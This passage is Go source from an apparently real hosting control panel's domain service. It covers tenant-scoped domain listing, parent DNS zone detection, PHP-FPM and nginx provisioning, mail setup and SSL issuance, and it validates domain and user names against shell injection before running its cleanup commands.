package services

import (
	"context"
	"crypto/rand"
	"encoding/hex"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"net/http"
	"os"
	"regexp"
	"strings"
	"sync"
	"time"

	"github.com/betazeninfotech/whm-cpanel-management/internal/agent"
	"github.com/betazeninfotech/whm-cpanel-management/internal/database"
	"github.com/betazeninfotech/whm-cpanel-management/internal/models"
	"github.com/betazeninfotech/whm-cpanel-management/pkg/mailer"
	"github.com/betazeninfotech/whm-cpanel-management/pkg/validator"
	"github.com/rs/zerolog/log"
	"go.mongodb.org/mongo-driver/bson"
	"go.mongodb.org/mongo-driver/bson/primitive"
	"go.mongodb.org/mongo-driver/mongo"
	"go.mongodb.org/mongo-driver/mongo/options"
)

func generateRandomPassword(length int) string {
	bytes := make([]byte, length/2+1)
	rand.Read(bytes)
	return hex.EncodeToString(bytes)[:length]
}

type DomainService struct {
	db       *mongo.Database
	dns      *DNSService
	ssl      *SSLService
	email    *EmailService
	notifier *NotifierService
	mailer   *mailer.Mailer // for OTP delivery on destructive bulk ops; SetMailer wires it post-construction
	cfg      DomainServiceConfig
	// cloudflareAutoConnect, when wired, is called (fire-and-forget) with the
	// zone target after a domain is created whose resolved DNS provider is
	// "cloudflare", so the new domain is connected + synced to Cloudflare in the
	// background. The callback still checks that Cloudflare is enabled/configured
	// and not disabled for this domain. nil = no Cloudflare hook.
	cloudflareAutoConnect func(domain string)
	// cloudflareDetect: see SetCloudflareDetect. nil = no detection.
	cloudflareDetect func(domain string)
	// defaultDNSProvider returns the operator's global "Default DNS Provider"
	// setting ("cloudflare"|"powerdns"), used when a create request omits
	// dns_provider. nil (or "") falls back to PowerDNS — the product default.
	defaultDNSProvider func() string
	// nameserverResolver returns the panel's configured nameservers (PowerDNS
	// form, trailing dot), used as the default NS set for a new primary zone.
	// nil falls back to the built-in dns1/dns2 pair.
	nameserverResolver func() []string
}

// SetCloudflareAutoConnect wires the fire-and-forget Cloudflare auto-connect
// hook. Called once from main.go. Optional — nil means new domains are not
// auto-connected (the operator connects them manually).
func (s *DomainService) SetCloudflareAutoConnect(fn func(domain string)) {
	s.cloudflareAutoConnect = fn
}

// SetCloudflareDetect wires the hook that is called (fire-and-forget) with the
// zone of a new domain that was NOT put on Cloudflare. It links the zone when
// the domain's nameservers turn out to be at Cloudflare in the panel's account,
// so its records do not stay on this server only. See LinkCloudflareZone.
func (s *DomainService) SetCloudflareDetect(fn func(domain string)) { s.cloudflareDetect = fn }

// SetDefaultDNSProviderResolver wires the resolver for the global "Default DNS
// Provider" setting, consulted when a create request omits dns_provider.
// Optional — nil means the create default is PowerDNS.
func (s *DomainService) SetDefaultDNSProviderResolver(fn func() string) { s.defaultDNSProvider = fn }

// SetNameserverResolver wires the resolver for the panel's configured
// nameservers (PowerDNS form). Optional — nil falls back to the built-in pair.
func (s *DomainService) SetNameserverResolver(fn func() []string) { s.nameserverResolver = fn }

// resolveDNSProvider turns a (possibly empty) request value into a concrete
// "cloudflare"|"powerdns" decision: the explicit choice wins; an empty value
// follows the operator's global default; and if that too is unset the product
// default is PowerDNS (Betazen DNS).
func (s *DomainService) resolveDNSProvider(reqProvider string) string {
	if p := NormalizeDNSProvider(reqProvider); p != "" {
		return p
	}
	if s.defaultDNSProvider != nil {
		if p := NormalizeDNSProvider(s.defaultDNSProvider()); p != "" {
			return p
		}
	}
	return DNSProviderPowerDNS
}

// zoneProvider reports the DNS provider that authoritatively serves `domain`'s
// zone: "cloudflare" when the panel's dns_zones row is Cloudflare-connected
// (provider=="cloudflare" or a cf_zone_id is set and it isn't explicitly
// disabled), else "powerdns". Used so a SUBDOMAIN inherits its parent zone's
// nature rather than getting an independent provider.
func (s *DomainService) zoneProvider(ctx context.Context, domain string) string {
	var z struct {
		Provider          string `bson:"provider"`
		CFZoneID          string `bson:"cf_zone_id"`
		CloudflareEnabled *bool  `bson:"cloudflare_enabled"`
	}
	err := s.db.Collection(database.ColDNSZones).
		FindOne(ctx, bson.M{"domain": strings.ToLower(strings.TrimSpace(domain))}).Decode(&z)
	if err != nil {
		return DNSProviderPowerDNS
	}
	if z.CloudflareEnabled != nil && !*z.CloudflareEnabled {
		return DNSProviderPowerDNS
	}
	if strings.EqualFold(z.Provider, DNSProviderCloudflare) || strings.TrimSpace(z.CFZoneID) != "" {
		return DNSProviderCloudflare
	}
	return DNSProviderPowerDNS
}

// SetMailer wires the shared mailer handle so the WHM Bulk Delete
// flow can email a 6-digit OTP to the admin's address before any
// destructive action runs. Optional — when nil (mailer not yet
// configured on a fresh install) the OTP code is logged to stderr
// instead so the operator can still test the flow via journalctl.
// Mirrors AuthService.SetMailer's contract.
func (s *DomainService) SetMailer(m *mailer.Mailer) { s.mailer = m }

// SetNotifier wires the shared NotifierService so Create can email the
// owning vendor that their domain is live. Called from main.go after
// NotifierService is constructed. Leaving it nil just means no email
// fires — safe for unit tests.
func (s *DomainService) SetNotifier(n *NotifierService) { s.notifier = n }

type DomainServiceConfig struct {
	SSLEmail  string // email for Let's Encrypt registration
	JWTSecret string // for encrypting FTP/mail passwords
	ServerIP  string // server IP for DNS A records
}

func NewDomainService(db *mongo.Database, dns *DNSService, ssl *SSLService, email *EmailService, cfg DomainServiceConfig) *DomainService {
	return &DomainService{db: db, dns: dns, ssl: ssl, email: email, cfg: cfg}
}

// parentZoneOf walks `domain`'s candidate parents and returns the
// SHORTEST registered parent — i.e., walks from the apex down toward
// most-specific. "" means the domain has no registered parent and
// should get its own DNS zone.
//
// Apex-wins (3.0.31+) replaced the prior most-specific-wins (3.0.24)
// rule because the latter was too easy to fool by stale dns_zones
// entries: pre-3.0.24 buggy GetOrCreateZone calls silently created
// Mongo rows for subdomain "zones" that PowerDNS never had. After
// the v3.0.24 lookup moved from `domains` to `dns_zones`, those
// orphan rows started winning the most-specific match and child
// creates routed through the wrong "parent" — e.g. a user with
//   dns_zones: { konsultkaro.com, api.users.konsultkaro.com }   ← second is stale
// creating `dev.api.users.konsultkaro.com` got subPart="dev"
// instead of "dev.api.users", and the A record either landed in
// the wrong zone or vanished entirely (if the stale "zone" had
// no pdns SOA).
//
// Apex-wins is robust to that stale state without needing the
// operator to clean up first: the shortest-suffix walk picks the
// real apex, and any stale subdomain dns_zones row is silently
// stepped over. Trade-off: when an operator legitimately delegates
// a subdomain (its own SOA + NS in pdns + a dns_zones row), the
// panel will still publish A/CNAME for deeper child names into
// the apex zone, not the delegated one. That's a niche case the
// panel's UI doesn't drive — operators with real delegations edit
// pdns directly via the WHM DNS Records page, where they can add
// records to whichever zone they choose.
//
// Pure function so iteration order is testable without a Mongo
// round-trip; findParentDomain wires this to the real dns_zones
// collection.
func parentZoneOf(domain string, isZone func(string) bool) string {
	d := strings.TrimSuffix(strings.TrimSpace(domain), ".")
	if d == "" {
		return ""
	}
	parts := strings.Split(d, ".")
	// Need at least 3 parts for a subdomain (e.g. app.example.com).
	if len(parts) < 3 {
		return ""
	}
	// Walk shortest-suffix-first (apex first). The two-label suffix
	// is the apex candidate; the longer suffixes are intermediate
	// labels that may or may not be stale dns_zones rows.
	for i := len(parts) - 2; i >= 1; i-- {
		candidate := strings.Join(parts[i:], ".")
		if isZone(candidate) {
			return candidate
		}
	}
	return ""
}

// findParentDomain returns the registered DNS parent of `domain` or ""
// if `domain` is itself a primary domain.
//
// CRITICAL: looks in dns_zones, NOT domains. A "subdomain" creation
// (DomainService.Create called with an FQDN that has a parent) writes
// a row into the domains collection so resource quotas can count it,
// but does NOT create a separate dns_zones row — the subdomain's A
// record lives inside its parent's zone. Querying domains here would
// greedy-match that subdomain entry as a parent for any
// even-deeper FQDN, slicing the new label down to the wrong relative
// form. Concrete reproduction:
//
//	dns_zones: {qwe.com}
//	domains:   {qwe.com, abc.xyz.qwe.com}   ← second is a panel subdomain
//
//	Create abc.abc.xyz.qwe.com.
//	OLD (looked in domains): findParentDomain returns abc.xyz.qwe.com,
//	subPart = TrimSuffix("abc.abc.xyz.qwe.com", ".abc.xyz.qwe.com") = "abc",
//	A record lands in zone abc.xyz.qwe.com which doesn't exist in
//	PowerDNS, the operator sees "label = abc only".
//	NEW (looks in dns_zones): returns qwe.com, subPart = "abc.abc.xyz",
//	A record lands correctly in zone qwe.com as abc.abc.xyz.
//
// Delegated subdomain zones still work: if the operator explicitly
// CreateZone'd corp.example.com as its own zone, it lives in
// dns_zones and most-specific-wins correctly puts
// app.corp.example.com under it.
func findParentDomain(ctx context.Context, db *mongo.Database, domain string) string {
	col := db.Collection(database.ColDNSZones)
	return parentZoneOf(domain, func(candidate string) bool {
		n, err := col.CountDocuments(ctx, bson.M{"domain": candidate})
		return err == nil && n > 0
	})
}

func (s *DomainService) List(ctx context.Context, page, limit int, search string) ([]models.Domain, int64, error) {
	col := s.db.Collection(database.ColDomains)
	filter := bson.M{}
	if search != "" {
		filter["$or"] = bson.A{
			bson.M{"domain": bson.M{"$regex": search, "$options": "i"}},
			bson.M{"user": bson.M{"$regex": search, "$options": "i"}},
		}
	}
	// Multi-tenant: vendor_admin / vendor_staff only see domains owned by
	// users in their tenant. middleware.InjectScope attaches the scope to
	// ctx; vendor_owner gets nil scope and sees everything.
	if scope := GetCallerScope(ctx); scope != nil {
		filter = scope.ApplyTo(ctx, s.db, "user", filter)
	}

	total, err := col.CountDocuments(ctx, filter)
	if err != nil {
		return nil, 0, err
	}

	skip := int64((page - 1) * limit)
	opts := options.Find().SetSkip(skip).SetLimit(int64(limit)).SetSort(bson.D{{Key: "created_at", Value: -1}})
	cursor, err := col.Find(ctx, filter, opts)
	if err != nil {
		return nil, 0, err
	}
	defer cursor.Close(ctx)

	var domains []models.Domain
	if err := cursor.All(ctx, &domains); err != nil {
		return nil, 0, err
	}
	if domains == nil {
		domains = []models.Domain{}
	}
	// Hierarchical re-sort: apex first, then its subdomains immediately
	// underneath. Operators see apex example.com → app.example.com →
	// api.app.example.com grouped together rather than the creation-
	// time jumble where children show above their parent because the
	// operator added them later. Re-sort is stable so domains that
	// hash to the same reverse-label key (shouldn't happen — domain
	// is uniquely indexed — but defensive) keep their creation order.
	SortDomainsHierarchical(domains)
	return domains, total, nil
}

// EnrichOwnerEmails populates the (transient) OwnerEmail field on each
// domain by walking from the domain's linux owner up to its tenant
// root. Used by the SSL page to autofill the Issue Certificate
// "Email" field — the operator picks N domains and the modal already
// knows whose vendor reg email to default to.
//
// The lookup is cached per username inside the loop so a vendor with
// 50 domains still costs one lookup, not 50. Failures are silent: a
// domain whose owner can't be resolved just keeps OwnerEmail = "" and
// the frontend falls back to its own auth-me email or asks the
// operator to type one. Never errors — enrichment is best-effort.
func (s *DomainService) EnrichOwnerEmails(ctx context.Context, domains []models.Domain) {
	if len(domains) == 0 {
		return
	}
	cache := make(map[string]string, len(domains))
	for i := range domains {
		user := strings.TrimSpace(domains[i].User)
		if user == "" {
			continue
		}
		if email, ok := cache[user]; ok {
			domains[i].OwnerEmail = email
			continue
		}
		email, _ := LookupVendorEmailForUsername(ctx, s.db, user)
		cache[user] = email
		domains[i].OwnerEmail = email
	}
}

func (s *DomainService) GetByID(ctx context.Context, id string) (*models.Domain, error) {
	oid, err := primitive.ObjectIDFromHex(id)
	if err != nil {
		return nil, fmt.Errorf("invalid domain ID")
	}
	col := s.db.Collection(database.ColDomains)
	var domain models.Domain
	if err := col.FindOne(ctx, bson.M{"_id": oid}).Decode(&domain); err != nil {
		return nil, err
	}
	// Multi-tenant: don't leak a domain from another vendor's tenant via ID guessing.
	if scope := GetCallerScope(ctx); scope != nil {
		if err := scope.AssertOwns(ctx, s.db, domain.User); err != nil {
			return nil, fmt.Errorf("domain not found")
		}
	}
	return &domain, nil
}

// DomainEnvironments is the canonical, ordered set of deployment tiers a
// domain can be tagged with. "prod" is index 0 so it stays the default.
// Kept here (service layer) so the create path, the Update whitelist, and
// any future bulk-import column all agree on the valid set.
var DomainEnvironments = []string{"prod", "dev", "test", "local"}

// NormalizeDomainEnvironment lower-cases + trims the caller-supplied
// environment and maps anything outside the known set (including empty)
// back to "prod". This is the single gate every write path runs through
// so a typo or a crafted API body can never persist an unknown tier.
func NormalizeDomainEnvironment(env string) string {
	env = strings.ToLower(strings.TrimSpace(env))
	for _, valid := range DomainEnvironments {
		if env == valid {
			return env
		}
	}
	return "prod"
}

// DNS provider choices accepted at domain-create time.
const (
	DNSProviderCloudflare = "cloudflare"
	DNSProviderPowerDNS   = "powerdns"
)

// NormalizeDNSProvider maps any create-time dns_provider input to a known value,
// or "" when the caller sent nothing (so Create can fall back to the operator's
// global "Default DNS Provider" setting). "betazen"/"pdns"/"bind" are accepted
// aliases for PowerDNS; "cf" for Cloudflare.
func NormalizeDNSProvider(p string) string {
	switch strings.ToLower(strings.TrimSpace(p)) {
	case DNSProviderCloudflare, "cf":
		return DNSProviderCloudflare
	case DNSProviderPowerDNS, "betazen", "betazen-dns", "pdns", "bind":
		return DNSProviderPowerDNS
	default:
		return "" // "use the panel default"
	}
}

// ErrDomainExists is returned by Create when the panel already has the domain.
var ErrDomainExists = errors.New("domain already exists")

// domainExistsError is the message a caller sees for a domain the panel already
// has. The owning account is named only when the caller may see it: a vendor must
// not learn who else on the server holds a domain.
func domainExistsError(domain, owner string, ownerVisible bool) error {
	if !ownerVisible || owner == "" {
		return fmt.Errorf("%w: %s is already on this server", ErrDomainExists, domain)
	}
	return fmt.Errorf("%w: %s is already on this server under account %q. To give it to another account, open it in the Domains list and use Move to account", ErrDomainExists, domain, owner)
}

// ensureDomainNotTaken must pass BEFORE Create touches the disk: the steps after
// it remove and rewrite the domain's nginx vhost and PHP pool, so a duplicate
// caught only by the unique index on insert has already replaced the live site's
// config with an empty one, possibly under another account.
func (s *DomainService) ensureDomainNotTaken(ctx context.Context, domain string) error {
	var existing models.Domain
	err := s.db.Collection(database.ColDomains).FindOne(ctx, bson.M{"domain": domain},
		options.FindOne().SetProjection(bson.M{"user": 1})).Decode(&existing)
	if errors.Is(err, mongo.ErrNoDocuments) {
		return nil
	}
	if err != nil {
		return fmt.Errorf("could not check whether %s already exists: %w", domain, err)
	}
	visible := true
	if scope := GetCallerScope(ctx); scope != nil {
		visible = scope.AssertOwns(ctx, s.db, existing.User) == nil
	}
	return domainExistsError(domain, existing.User, visible)
}

func (s *DomainService) Create(ctx context.Context, req *models.CreateDomainRequest) (*models.Domain, error) {
	// setupWarnings accumulates non-fatal status messages from the
	// zone / mail / SSL / mailbox sub-flows. Pre-3.1.16 these went
	// to stderr only — invisible to a bulk-upload operator and
	// silently masked by the "domain created" success result. Now
	// every sub-step that can fail without aborting the create
	// appends a human-readable line here, and we stamp the slice
	// onto the returned Domain so the caller (single handler,
	// bulk-upload row, programmatic API) can render them.
	var setupWarnings []string
	warn := func(format string, args ...interface{}) {
		setupWarnings = append(setupWarnings, fmt.Sprintf(format, args...))
	}

	// Security (audit §8c): req.Domain is interpolated into shell commands
	// (e.g. `rm -f /run/php/*-fpm-<domain>.sock`, DNS/mail setup). Normalise +
	// reject any non-shell-safe domain at the service boundary so a crafted
	// name can't inject commands as root. Covers single create, bulk-upload
	// and the programmatic API.
	req.Domain = strings.ToLower(strings.TrimSpace(req.Domain))
	if !validator.IsSafeDNSName(req.Domain) {
		return nil, fmt.Errorf("invalid domain name %q: only letters, digits, '.', '-' and '_' are allowed", req.Domain)
	}

	// Security (audit §8d): req.User is interpolated, UNQUOTED, into shell
	// commands too — it becomes the FTP virtual-user name in
	// `bash -c "... pure-pw useradd <user> ..."` (agent.CreateFTPAccount) and
	// flows into chown/su paths. Mongo-existence (below) normally constrains
	// it to a panel-provisioned username, but gate it at the boundary with the
	// same shell-safe charset as the domain so a crafted req.User can never
	// break out of its quoting context and run commands as root. A legitimate
	// linux username is always within this set; anything outside it could not
	// own a working account anyway.
	req.User = strings.TrimSpace(req.User)
	if !validator.IsSafeDNSName(req.User) {
		return nil, fmt.Errorf("invalid user name %q: only letters, digits, '.', '-' and '_' are allowed", req.User)
	}

	// Validate that the user account exists
	userCol := s.db.Collection(database.ColUsers)
	count, _ := userCol.CountDocuments(ctx, bson.M{"username": req.User})
	if count == 0 {
		return nil, fmt.Errorf("user account '%s' not found", req.User)
	}

	// Tenant-scope guard: a non-owner caller can only create domains
	// under their own tenant. vendor_owner (the platform admin) is
	// unrestricted. Without this the frontend's read-only Account
	// field is defence-in-depth only — a crafted curl could still POST
	// req.user = "<another-tenant>" and create a domain under their
	// account. AssertOwns returns nil for vendor_owner and for
	// anyone whose tenant matches the target user.
	if scope := GetCallerScope(ctx); scope != nil {
		if err := scope.AssertOwns(ctx, s.db, req.User); err != nil {
			return nil, fmt.Errorf("you don't have permission to create domains under %q", req.User)
		}
	}

	if err := s.ensureDomainNotTaken(ctx, req.Domain); err != nil {
		return nil, err
	}

	// Ensure the Linux system user exists BEFORE we create + chown the domain
	// directory to it. A panel account migrated from another server keeps its
	// mongo `users` row, but the transfer doesn't always recreate the matching
	// system user on the destination — so the very first domain-create under
	// such an account died at `chown: invalid user: '<user>:<user>'`
	// (CreateDomainDirectory → EnsureWebPerms). ensureUser is idempotent
	// (`id` → `useradd -m -s /bin/bash`) and is the same guard the app /
	// project / backup provisioning paths already run; domain-create was the
	// one flow that skipped it.
	if err := ensureUser(ctx, req.User); err != nil {
		return nil, fmt.Errorf("failed to ensure system user %q: %w", req.User, err)
	}

	// Pre-cleanup: remove any leftover files from a previously deleted domain with the same name.
	// This prevents "nginx config test failed" errors when re-adding a domain.
	agent.DeleteVhost(ctx, req.Domain)
	agent.DeletePHPPool(ctx, req.Domain)
	agent.RunCommand(ctx, "bash", "-c", fmt.Sprintf("rm -f /run/php/*-fpm-%s.sock", req.Domain))

	// 1. Create domain directory under user's home (also sets /home/{user} to 711)
	if err := agent.CreateDomainDirectory(ctx, req.User, req.Domain); err != nil {
		return nil, fmt.Errorf("failed to create domain directory: %w", err)
	}

	// 2. Create PHP-FPM pool (named after domain, runs as user)
	if err := agent.CreatePHPPool(ctx, req.Domain, req.User, req.PHPVersion); err != nil {
		return nil, fmt.Errorf("failed to create PHP pool: %w", err)
	}

	// 3. Create Nginx vhost (HTTP only initially, will upgrade to SSL after cert is issued).
	// DocumentRoot is forwarded so a caller (single create, bulk row,
	// programmatic API) can pin a custom docroot at provision time;
	// empty falls back to /home/<user>/domains/<domain>/public_html
	// inside agent.CreateVhost.
	vhostCfg := &agent.VhostConfig{
		Domain:       req.Domain,
		User:         req.User,
		PHPVersion:   req.PHPVersion,
		DocumentRoot: strings.TrimSpace(req.DocumentRoot),
	}
	if err := agent.CreateVhost(ctx, vhostCfg); err != nil {
		return nil, fmt.Errorf("failed to create vhost: %w", err)
	}

	// 4. Set disk quota if specified
	if req.DiskQuotaMB > 0 {
		if err := agent.SetDiskQuota(ctx, req.User, req.DiskQuotaMB); err != nil {
			fmt.Fprintf(os.Stderr, "warning: failed to set disk quota: %v\n", err)
		}
	}

	now := time.Now()
	// Parse optional registration dates. parseFlexibleDate accepts both
	// YYYY-MM-DD (the HTML date input's default) and full RFC3339 so the
	// API stays friendly whether the caller is our UI or a script.
	registeredOn := parseFlexibleDate(req.RegisteredOn)
	expiresOn := parseFlexibleDate(req.ExpiresOn)

	// 3.1.88 — stamp creation source so the Domains list can show
	// "manual / bulk_upload / api" badges + filter. Bulk-upload +
	// programmatic API handlers populate req.Source before calling
	// Create; the manual-create handler leaves it blank, and we
	// default to "manual" here so legacy callers stay correct.
	source := strings.TrimSpace(req.Source)
	if source == "" {
		source = "manual"
	}
	// Mail provisioning decision (v3.1.296 — re-honor the subdomain_mail opt-in
	// that v3.1.252 had made unconditional):
	//   - SUBDOMAIN: gets mail ONLY when req.SubdomainMail is set (on ANY path) —
	//     default OFF, so a web-only subdomain (e.g. restaurant.example.com) no
	//     longer gets MX/SPF/DMARC/DKIM records it never asked for.
	//   - PRIMARY: always gets mail on the UI/bulk paths; the external API
	//     (Source=="api") NEVER auto-provisions mail — the caller opts in via
	//     subdomain_mail:true or the enable-mail endpoint. "Enable later" still
	//     works on every path through the Enable Mail action (which sets Mail=true).
	// This single flag drives BOTH the persisted Mail field AND whether the
	// DNS/Postfix/DKIM mail wiring below actually runs, so they can never drift.
	domainHasMail := req.SubdomainMail
	if findParentDomain(ctx, s.db, req.Domain) == "" && source != "api" {
		domainHasMail = true // primary domain via UI/bulk always gets mail
	}
	domain := models.Domain{
		Domain:           req.Domain,
		User:             req.User,
		Mail:             domainHasMail,
		PHPVersion:       req.PHPVersion,
		DiskQuotaMB:      req.DiskQuotaMB,
		BandwidthLimitGB: req.BandwidthLimitGB,
		MaxDatabases:     req.MaxDatabases,
		MaxEmailAccounts: req.MaxEmailAccounts,
		MaxSubdomains:    req.MaxSubdomains,
		MaxApps:          req.MaxApps,
		Registrar:        strings.TrimSpace(req.Registrar),
		RegisteredOn:     registeredOn,
		ExpiresOn:        expiresOn,
		AutoRenew:        req.AutoRenew,
		Nameservers:      req.Nameservers,
		Status:           "active",
		DocumentRoot:     strings.TrimSpace(req.DocumentRoot),
		Source:           source,
		Environment:      NormalizeDomainEnvironment(req.Environment),
		CreatedAt:        now,
		UpdatedAt:        now,
	}

	col := s.db.Collection(database.ColDomains)
	result, err := col.InsertOne(ctx, domain)
	if mongo.IsDuplicateKeyError(err) {
		// Two creates of the same name raced past ensureDomainNotTaken.
		return nil, domainExistsError(req.Domain, "", false)
	}
	if err != nil {
		return nil, fmt.Errorf("failed to save domain record: %w", err)
	}
	domain.ID = result.InsertedID.(primitive.ObjectID)

	// Outbound webhook fan-out — fire-and-forget; webhook service handles
	// retries and delivery logging. Scoped by tenant so vendors see only
	// their own domain events; owner-issued endpoints see everything.
	EmitEvent(ctx, "domain.created", LookupTenantIDForUsername(ctx, s.db, domain.User), map[string]any{
		"id":          domain.ID.Hex(),
		"domain":      domain.Domain,
		"user":        domain.User,
		"php_version": domain.PHPVersion,
	})

	// Tell the owning vendor their domain is live — fires BEFORE
	// auto-SSL so the chronology of emails matches the reality
	// ("new domain added" → "SSL issued"). Background context so a
	// slow SMTP relay can't stall the rest of the create flow; errors
	// are logged inside the notifier (zerolog) rather than bubbled up.
	if s.notifier != nil {
		go func(d models.Domain, ip string) {
			_ = s.notifier.NotifyNewDomain(context.Background(), &d, ip)
		}(domain, s.cfg.ServerIP)
	}

	// 5. DNS setup: detect if subdomain of an existing domain
	if s.dns != nil {
		serverIP := req.ServerIP
		if serverIP == "" {
			serverIP = s.cfg.ServerIP
		}

		parentDomain := findParentDomain(ctx, s.db, req.Domain)
		if parentDomain != "" {
			// Subdomain: add A record to parent zone instead of creating a new zone
			// pdnsutil expects relative name (e.g. "app"), not FQDN
			subPart := strings.TrimSuffix(req.Domain, "."+parentDomain)
			// Bootstrap TTLs (A=30s, CNAME=60s) — mirrors the
			// services.bootstrapTTLFor policy. Subdomain operators
			// iterate a lot in the first hours (different upstream,
			// nginx config still settling); short TTLs let those
			// changes propagate without a long wait.
			recReq := &models.CreateRecordRequest{
				Type:  "A",
				Name:  subPart,
				Value: serverIP,
				TTL:   bootstrapTTLFor("A"),
			}
			// AddRecord failures used to go to stderr only — invisible to
			// the operator, so the panel happily reported "subdomain
			// created successfully" even when DNS was broken (the orphan
			// rows from app.thewaapi.com / api.lamdainfotech.thewaapi.com
			// in the user's report). We now also write a structured zerolog
			// entry so journalctl tail surfaces the cause AND keep the
			// stderr line for backwards-compatible operator scripts that
			// grep for "warning:". Duplicate-record errors are downgraded
			// to debug because they're a harmless re-create.
			if _, err := s.dns.AddRecord(ctx, parentDomain, recReq); err != nil {
				if strings.Contains(err.Error(), "already exists") {
					log.Debug().Err(err).Str("domain", req.Domain).
						Str("parent_zone", parentDomain).Str("name", subPart).
						Msg("subdomain DNS A record already present")
				} else {
					log.Error().Err(err).Str("domain", req.Domain).
						Str("parent_zone", parentDomain).Str("name", subPart).
						Msg("failed to add subdomain DNS A record — site will not resolve until heal-dns runs")
					fmt.Fprintf(os.Stderr, "warning: failed to add subdomain DNS record for %s: %v\n", req.Domain, err)
					warn("subdomain A record add failed: %v (run bzpanel heal-dns to backfill)", err)
				}
			}
			// Also add www.subdomain CNAME (e.g. www.app -> app.example.com.)
			wwwRecReq := &models.CreateRecordRequest{
				Type:  "CNAME",
				Name:  "www." + subPart,
				Value: req.Domain + ".",
				TTL:   bootstrapTTLFor("CNAME"),
			}
			if _, err := s.dns.AddRecord(ctx, parentDomain, wwwRecReq); err != nil {
				if strings.Contains(err.Error(), "already exists") {
					log.Debug().Err(err).Str("domain", req.Domain).
						Msg("subdomain www CNAME already present")
				} else {
					log.Error().Err(err).Str("domain", req.Domain).
						Str("parent_zone", parentDomain).Str("name", "www."+subPart).
						Msg("failed to add subdomain DNS www CNAME — heal-dns can backfill")
					fmt.Fprintf(os.Stderr, "warning: failed to add www DNS record for %s: %v\n", req.Domain, err)
				}
			}
			// v3.1.252: the legacy `cname.<subdomain>` flat alias is no
			// longer created — a new subdomain gets only the `www.<sub>`
			// CNAME above (plus its own A record).

			// Wire mail for the subdomain. Previously we stopped at the A
			// + www CNAME above, which meant that creating a mailbox like
			// admin@sub.example.com later produced broken mail flow:
			//   * no MX record at `sub` → external senders fell back to
			//     the A record; SPF then failed on hostname mismatch.
			//   * no OpenDKIM signing table entry for the subdomain →
			//     outbound mail went unsigned.
			//   * sub.example.com wasn't in virtual_mailbox_domains until
			//     the first CreateMailbox ran, so any inbound delivery
			//     that raced mailbox creation bounced.
			// SetupSubdomainMail plugs all three holes by registering the
			// subdomain in OpenDKIM + Postfix and publishing MX / SPF /
			// DMARC / DKIM records into the parent zone.
			//
			// OPT-IN (v3.1.296): a subdomain gets the shared Betazen MX wired ONLY
			// when the operator asked (domainHasMail == req.SubdomainMail here).
			// SetupSubdomainMail registers the subdomain in OpenDKIM + Postfix and
			// publishes MX (-> the shared mail host) / SPF / DMARC / DKIM into the
			// parent zone — without the Postfix registration a bare MX record would
			// bounce (virtual_mailbox_domains is a static list). When mail is OFF we
			// skip ALL of it, so a web-only subdomain stays clean (no MX/SPF/DMARC/
			// DKIM). The operator can turn it on later via the Enable Mail action.
			// v3.1.252 had made this unconditional; v3.1.296 restores the opt-in the
			// subdomain_mail field + UI checkbox always advertised.
			if domainHasMail {
				if err := s.dns.SetupSubdomainMail(ctx, subPart, parentDomain, serverIP); err != nil {
					log.Error().Err(err).Str("domain", req.Domain).
						Msg("subdomain mail setup failed — outbound mail will be unsigned and inbound may bounce")
					fmt.Fprintf(os.Stderr, "warning: mail setup for subdomain %s failed: %v\n", req.Domain, err)
					warn("subdomain mail setup failed: %v (re-run from the domain's Enable Mail action)", err)
				}
			}
		} else {
			// Primary domain: create full DNS zone with mail server setup.
			// Nameservers = the caller's explicit list, else the panel's configured
			// nameservers (Server Settings → Nameservers), else the built-in pair.
			nameservers := req.Nameservers
			if len(nameservers) == 0 && s.nameserverResolver != nil {
				nameservers = s.nameserverResolver()
			}
			if len(nameservers) == 0 {
				nameservers = []string{"dns1.betazeninfotech.com.", "dns2.betazeninfotech.com."}
			}
			dnsReq := &models.CreateZoneRequest{
				Domain:      req.Domain,
				ServerIP:    serverIP,
				AdminEmail:  "hostmaster." + req.Domain,
				Nameservers: nameservers,
				// Primary mail-off (external API without opt-in) → don't provision
				// the mail server / MX/SPF/DMARC/DKIM for this zone.
				SkipMail: !domainHasMail,
			}
			// Pre-3.1.16 this error was discarded — a `pdnsutil
			// create-zone` failure left the domain row stamped
			// "active" with NO DNS authority on the box. Mail setup
			// inside CreateZone never ran (it's chained off zone
			// creation), Let's Encrypt would later fail HTTP-01
			// because the panel-side A record was nowhere on disk,
			// and the operator had no way to find the failure short
			// of tailing journalctl. Surface it now.
			if _, zErr := s.dns.CreateZone(ctx, dnsReq); zErr != nil {
				log.Error().Err(zErr).Str("domain", req.Domain).
					Msg("apex zone create failed — DNS won't resolve, mail setup didn't run")
				warn("apex zone create failed: %v (DNS won't resolve until heal-dns runs or the operator retries)", zErr)
			}
		}
	}

	// 6. Auto-issue SSL certificate and upgrade nginx to HTTPS
	// DNS may not have propagated yet, so retry with delays
	if s.ssl != nil && !req.DeferSSL {
		sslEmail := s.cfg.SSLEmail
		if sslEmail == "" {
			sslEmail = "admin@betazeninfotech.com"
		}
		// Cover the `www` alias on the same cert (v3.1.252: the legacy
		// `cname.<domain>` alias is no longer created, so it's dropped from
		// the SAN list — including it would fail HTTP-01 against a name that
		// no longer resolves). Let's Encrypt verifies each SAN via HTTP-01
		// against the already-published nginx vhost — the same retry-with-
		// backoff the www case relies on covers DNS propagation.
		sslReq := &models.IssueLetsEncryptRequest{
			Domain:            req.Domain,
			Email:             sslEmail,
			AdditionalDomains: []string{"www." + req.Domain},
		}
		// Try SSL issuance with retries (DNS propagation can take a few seconds)
		var sslErr error
		for attempt := 1; attempt <= 3; attempt++ {
			if _, sslErr = s.ssl.IssueLetsEncrypt(ctx, sslReq); sslErr == nil {
				break
			}
			fmt.Fprintf(os.Stderr, "warning: auto-SSL attempt %d failed for %s: %v\n", attempt, req.Domain, sslErr)
			if attempt < 3 {
				time.Sleep(time.Duration(attempt*10) * time.Second) // 10s, 20s delay
			}
		}
		if sslErr != nil {
			fmt.Fprintf(os.Stderr, "warning: auto-SSL failed after 3 attempts for %s: %v\n", req.Domain, sslErr)
			warn("SSL issuance failed after 3 attempts: %v (DNS may not have propagated; click Issue Certificate on the SSL page once `dig @1.1.1.1 %s` returns this server's IP)", sslErr, req.Domain)
			// Tell the vendor the SSL attempt gave up so they can fix
			// DNS / firewall and retry from the panel. The reason
			// string here is already the friendly form produced by
			// SSLService.friendlyCertbotError.
			if s.notifier != nil {
				go func(dom, reason string) {
					_ = s.notifier.NotifySSLFailed(context.Background(), dom, reason, 3)
				}(req.Domain, sslErr.Error())
			}
		}
